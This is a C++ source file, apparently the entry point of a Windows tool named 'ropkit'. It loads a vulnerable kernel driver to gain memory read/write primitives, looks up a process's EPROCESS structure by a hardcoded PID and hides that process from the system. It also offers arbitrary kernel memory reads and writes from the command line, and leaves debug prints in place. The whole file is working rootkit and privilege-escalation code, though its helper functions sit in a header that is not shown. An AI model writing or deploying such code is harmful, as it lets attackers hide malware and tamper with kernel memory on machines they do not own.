#include <iostream>
#include <string>
#include "global.h"

using namespace std;

int main(int argc, char** argv) {

    VulnerableDriver driver;
    driver.EnablePrimitives();
    printf("hi");


    HANDLE getthreadHandle = createdummyThread();

    if (getthreadHandle == (HANDLE)-1)
    {
        printf("[-] Error! Couldn't create the \"dummy thread\". Error: 0x%lx\n", GetLastError());
        return 1;
    }
    printf("[+] Created the \"dummy thread\"!\n");






    printf("[+] Eprocess heading stuff");
    UINT64 idk = getprocessbypid(driver, 8452);
    printf("idk: %llx", idk);

    hideprocessbypid(driver, 8452);

    //simple test code
    uint64_t addr = std::stoull(argv[1], nullptr, 16);
    std::string mode = argv[2];

    if (mode == "read") {
        uint8_t buf[64] = { 0 };
        driver.Read((UINT64*) & buf, addr, sizeof(buf));
            for (int i = 0; i < 64; i++) {
                printf("%02X ", buf[i]);
                if ((i + 1) % 16 == 0) printf("\n");
            }
        
    }
    else if (mode == "write" && argc == 4) {
        UINT64 val = std::stoull(argv[3], nullptr, 16);
        driver.Write(addr, val);
        printf("[+] Wrote %llx to %llx\n", val, addr);
    }else {
        printf("Call like so: ropkit address read. or ropkit address write value.\n");
    }

    driver.CleanUp();
    return 0;
}